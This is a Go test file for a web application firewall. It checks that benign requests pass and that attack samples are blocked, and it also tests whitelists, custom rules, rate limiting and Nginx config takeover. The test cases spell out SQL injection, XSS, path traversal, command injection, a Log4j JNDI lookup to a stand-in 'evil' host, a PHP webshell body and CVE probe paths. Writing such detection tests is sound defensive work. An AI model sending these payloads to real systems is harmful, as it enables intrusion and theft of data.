package main

import (
	"os"
	"path/filepath"
	"testing"
)

func testStore(t *testing.T) *Store {
	t.Helper()
	dir := t.TempDir()
	st, err := NewStore(Config{DataDir: dir, VhostDir: filepath.Join(dir, "vhosts"), GeoFile: ""})
	if err != nil {
		t.Fatalf("NewStore: %v", err)
	}
	return st
}

func TestBenignRequestsPass(t *testing.T) {
	st := testStore(t)
	cases := []struct {
		method, url, body string
		headers           map[string]string
	}{
		{"GET", "/", "", map[string]string{"User-Agent": "Mozilla/5.0"}},
		{"GET", "/index.php?id=1&page=2", "", map[string]string{"User-Agent": "Mozilla/5.0"}},
		{"GET", "/search?q=%E4%BD%A0%E5%A5%BD", "", map[string]string{"User-Agent": "Mozilla/5.0"}},
		{"GET", "/api/users/12345", "", map[string]string{"User-Agent": "Mozilla/5.0"}},
		{"GET", "/items?sort=price&order=asc", "", map[string]string{"User-Agent": "Mozilla/5.0"}},
		{"GET", "/api/health", "", map[string]string{"User-Agent": "curl/7.68"}},
		{"POST", "/api/login", `{"username":"admin","password":"secret"}`, map[string]string{"User-Agent": "Mozilla/5.0"}},
		{"GET", "/image/logo-2024.png", "", map[string]string{"User-Agent": "Mozilla/5.0"}},
		{"GET", "/docs?anchor=table", "", map[string]string{"User-Agent": "Mozilla/5.0"}},
	}
	for _, c := range cases {
		v := Simulate(st, c.method, c.url, c.body, c.headers, "1.2.3.4")
		if v.Action == "block" {
			t.Errorf("良性请求被拦: %s %s -> %s %s", c.method, c.url, v.RuleID, v.Name)
		}
	}
}

func TestAttackSamplesBlocked(t *testing.T) {
	st := testStore(t)
	cases := []struct {
		method, url, ua, want string
	}{
		{"GET", "/item?id=1%20union%20select%201,2,3", "Mozilla/5.0", "SQLI-001"},
		{"GET", "/?id=1' or '1'='1", "Mozilla/5.0", "SQLI-002"},
		{"GET", "/?id=1 and sleep(5)", "Mozilla/5.0", "SQLI-003"},
		{"GET", "/x?y=1;drop table users", "Mozilla/5.0", "SQLI-005"},
		{"GET", "/?file=/etc/passwd", "Mozilla/5.0", "TRAV-002"},
		{"GET", "/static/../../etc/passwd", "Mozilla/5.0", "TRAV-001"},
		{"GET", "/search?q=<script>alert(1)</script>", "Mozilla/5.0", "XSS-001"},
		{"GET", "/?q=<img src=x onerror=alert(1)>", "Mozilla/5.0", "XSS-002"},
		{"GET", "/view?url=javascript:alert(document.cookie)", "Mozilla/5.0", "XSS-003"},
		{"GET", "/?cmd=;cat /etc/passwd", "Mozilla/5.0", "RCE-002"},
		{"GET", "/?f=php://filter/convert.base64-encode/resource=index.php", "Mozilla/5.0", "RCE-008"},
		{"GET", "/.env", "Mozilla/5.0", "SENS-001"},
		{"GET", "/.git/config", "Mozilla/5.0", "SENS-001"},
		{"GET", "/backup.zip", "Mozilla/5.0", "SENS-003"},
		{"GET", "/phpinfo.php", "Mozilla/5.0", "SENS-004"},
		{"GET", "/", "sqlmap/1.7", "SCAN-001"},
		{"GET", "/cgi-bin/.%2e/%2e%2e/%2e%2e/etc/passwd", "Mozilla/5.0", "CVE-2021-41773"},
		{"GET", "/actuator/env", "Mozilla/5.0", "SENS-007"},
		{"GET", "/mgmt/tm/util/bash", "Mozilla/5.0", "CVE-2022-1388"},
	}
	for _, c := range cases {
		v := Simulate(st, c.method, c.url, "", map[string]string{"User-Agent": c.ua}, "1.2.3.4")
		if v.Action != "block" {
			t.Errorf("攻击未拦截: %s (期望 %s, 实际 %s/%s)", c.url, c.want, v.Action, v.RuleID)
		}
	}
}

func TestDoubleEncodingAndCaseBypass(t *testing.T) {
	st := testStore(t)
	v := Simulate(st, "GET", "/item?id=1%2527%2520OR%2520%25271%2527%253D%25271", "", map[string]string{"User-Agent": "Mozilla/5.0"}, "1.2.3.4")
	if v.Action != "block" {
		t.Errorf("双重编码未拦住: %+v", v)
	}
	v = Simulate(st, "GET", "/?q=%3CScRiPt%3Ealert(1)%3C/ScRiPt%3E", "", map[string]string{"User-Agent": "Mozilla/5.0"}, "1.2.3.4")
	if v.Action != "block" {
		t.Errorf("混合大小写 XSS 未拦住")
	}
	if decodeValue("%2527") != "'" {
		t.Errorf("decodeValue 两层解码错误")
	}
}

func TestLogOnlyRule(t *testing.T) {
	st := testStore(t)
	v := Simulate(st, "GET", "/api/health", "", map[string]string{"User-Agent": "curl/7.68"}, "1.2.3.4")
	if v.Action != "log" || v.RuleID != "SCAN-002" {
		t.Errorf("curl UA 应为 log/SCAN-002, got %s/%s", v.Action, v.RuleID)
	}
}

func TestHeaderBodyMethodTargets(t *testing.T) {
	st := testStore(t)
	v := Simulate(st, "GET", "/", "", map[string]string{"User-Agent": "Mozilla/5.0", "X-Api": "${jndi:ldap://evil/x}"}, "1.2.3.4")
	if v.Action != "block" || v.RuleID != "RCE-003" {
		t.Errorf("Log4j JNDI 未拦: %+v", v)
	}
	v = Simulate(st, "POST", "/upload", "<?php eval($_POST['x']);", map[string]string{"User-Agent": "Mozilla/5.0"}, "1.2.3.4")
	if v.Action != "block" || v.RuleID != "RCE-006" {
		t.Errorf("WebShell 请求体未拦: %+v", v)
	}
	v = Simulate(st, "TRACE", "/", "", nil, "1.2.3.4")
	if v.Action != "block" || v.RuleID != "PROTO-001" {
		t.Errorf("TRACE 未拦: %+v", v)
	}
}

func TestWhitelist(t *testing.T) {
	st := testStore(t)
	if _, err := st.AddWhitelist("ip", "10.0.0.0/8", "内网"); err != nil {
		t.Fatal(err)
	}
	if _, err := st.AddWhitelist("path", "/api/search", "搜索"); err != nil {
		t.Fatal(err)
	}
	v := Simulate(st, "GET", "/item?id=1 union select 1,2", "", map[string]string{"User-Agent": "Mozilla/5.0"}, "10.1.2.3")
	if v.Action != "pass" {
		t.Errorf("CIDR 白名单未放行: %+v", v)
	}
	v = Simulate(st, "GET", "/api/search?q=<script>alert(1)</script>", "", map[string]string{"User-Agent": "Mozilla/5.0"}, "1.2.3.4")
	if v.Action != "pass" {
		t.Errorf("路径白名单未放行: %+v", v)
	}
	v = Simulate(st, "GET", "/api/logs?x=<script>alert(1)</script>", "", map[string]string{"User-Agent": "Mozilla/5.0"}, "1.2.3.4")
	if v.Action != "block" {
		t.Errorf("路径白名单不应放行其它前缀: %+v", v)
	}
	// rule 白名单：SQLI-002:/api/search 只豁免一条规则
	if _, err := st.AddWhitelist("rule", "SQLI-002:/api/search", ""); err != nil {
		t.Fatal(err)
	}
	v = Simulate(st, "GET", "/api/search?q=1' or '1'='1", "", map[string]string{"User-Agent": "Mozilla/5.0"}, "1.2.3.4")
	if v.Action == "block" && v.RuleID == "SQLI-002" {
		t.Errorf("rule 白名单未生效: %+v", v)
	}
}

func TestCustomRulesLifecycle(t *testing.T) {
	st := testStore(t)
	if len(st.Rules()) < 90 {
		t.Fatalf("内置规则数过少: %d", len(st.Rules()))
	}
	r, err := st.SaveRule(Rule{RuleID: "CUSTOM-001", Name: "拦截 /secret", Category: "custom", Target: "path",
		Pattern: `^/secret`, Action: "block", Severity: 4, Enabled: true})
	if err != nil {
		t.Fatal(err)
	}
	if r.RuleID != "CUSTOM-001" {
		t.Fatalf("保存失败: %+v", r)
	}
	v := Simulate(st, "GET", "/secret/info", "", map[string]string{"User-Agent": "Mozilla/5.0"}, "1.2.3.4")
	if v.Action != "block" || v.RuleID != "CUSTOM-001" {
		t.Errorf("自定义规则未生效: %+v", v)
	}
	if _, err := st.SaveRule(Rule{RuleID: "BAD-1", Pattern: "([unclosed", Action: "block", Target: "url", Enabled: true}); err == nil {
		t.Errorf("非法正则应被拒绝")
	}
	if st.DeleteRule("SQLI-001") {
		t.Errorf("内置规则不应被删除")
	}
	if !st.DeleteRule("CUSTOM-001") {
		t.Errorf("自定义规则应可删除")
	}
	v = Simulate(st, "GET", "/secret/info", "", map[string]string{"User-Agent": "Mozilla/5.0"}, "1.2.3.4")
	if v.Action == "block" {
		t.Errorf("删除后仍命中: %+v", v)
	}
}

func TestBuiltinRuleActionsOverride(t *testing.T) {
	st := testStore(t)
	r, _ := st.GetRule("SCAN-002")
	if r.Action != "log" {
		t.Fatalf("SCAN-002 默认应为 log")
	}
	if _, err := st.SaveRule(Rule{RuleID: "SCAN-002", Action: "block", Enabled: true}); err != nil {
		t.Fatal(err)
	}
	v := Simulate(st, "GET", "/api/health", "", map[string]string{"User-Agent": "curl/8.0"}, "1.2.3.4")
	if v.Action != "block" {
		t.Errorf("覆盖动作为 block 后应拦截: %+v", v)
	}
	// 恢复
	_, _ = st.SaveRule(Rule{RuleID: "SCAN-002", Action: "log", Enabled: true})
}

func TestRateLimiter(t *testing.T) {
	l := NewRateLimiter()
	allowed := 0
	for i := 0; i < 10; i++ {
		if l.Allow("k", 1, 3) {
			allowed++
		}
	}
	if allowed != 3 {
		t.Errorf("burst=3 只应放行 3 次，实际 %d", allowed)
	}
	total := 0
	for i := 0; i < 3; i++ {
		total = l.Hit("h", 60)
	}
	if total != 3 {
		t.Errorf("滑动窗口计数应为 3，实际 %d", total)
	}
	l.Reset("h")
	if l.Count("h", 60) != 0 {
		t.Errorf("Reset 未清空")
	}
}

func TestNginxTakeoverRestore(t *testing.T) {
	dir := t.TempDir()
	site := "server {\n    listen 80;\n    listen 443 ssl http2;\n    server_name example.com www.example.com;\n" +
		"    root /www/wwwroot/example.com;\n    ssl_certificate /x/fullchain.pem;\n    ssl_certificate_key /x/privkey.pem;\n" +
		"    location / { proxy_pass http://127.0.0.1:3000; }\n}\n"
	if err := os.WriteFile(filepath.Join(dir, "example.com.conf"), []byte(site), 0o644); err != nil {
		t.Fatal(err)
	}
	other := "server {\n    listen 8080;\n    server_name api.example.org;\n}\n"
	_ = os.WriteFile(filepath.Join(dir, "api.example.org.conf"), []byte(other), 0o644)

	sites := ListSites(dir)
	if len(sites) != 3 { // 3 个 server_name：api.example.org / example.com / www.example.com
		t.Fatalf("应解析到 3 个域名条目: %+v", sites)
	}
	certs := SSLCerts(dir)
	if certs["www.example.com"][0] != "/x/fullchain.pem" {
		t.Errorf("证书映射不对: %+v", certs)
	}

	changed, skipped, err := Takeover(dir, 18080, 18443)
	if err != nil {
		t.Fatal(err)
	}
	if len(changed) != 1 || len(skipped) != 1 {
		t.Fatalf("changed=%v skipped=%v", changed, skipped)
	}
	data, _ := os.ReadFile(filepath.Join(dir, "example.com.conf"))
	text := string(data)
	if !contains(text, "listen 127.0.0.1:18080;") || !contains(text, "listen 127.0.0.1:18443 ssl http2;") {
		t.Errorf("listen 未改写: %s", text)
	}
	if !contains(text, vhostMarker) {
		t.Errorf("缺少接管标记")
	}
	if _, err := os.Stat(filepath.Join(dir, ".shieldwaf-backup", "example.com.conf"+backupSuffix)); err != nil {
		t.Errorf("备份不存在: %v", err)
	}
	changed2, _, _ := Takeover(dir, 18080, 18443)
	if len(changed2) != 0 {
		t.Errorf("重复接管应幂等: %v", changed2)
	}
	restored, _ := Restore(dir)
	if len(restored) != 1 || restored[0] != "example.com.conf" {
		t.Errorf("还原结果不对: %v", restored)
	}
	data, _ = os.ReadFile(filepath.Join(dir, "example.com.conf"))
	if !contains(string(data), "\n    listen 80;\n") {
		t.Errorf("还原后 listen 80 未回来: %s", string(data))
	}
	if TakenOverCount(dir) != 0 {
		t.Errorf("还原后接管计数应为 0")
	}
}

func contains(s, sub string) bool {
	return len(s) >= len(sub) && (func() bool {
		for i := 0; i+len(sub) <= len(s); i++ {
			if s[i:i+len(sub)] == sub {
				return true
			}
		}
		return false
	})()
}
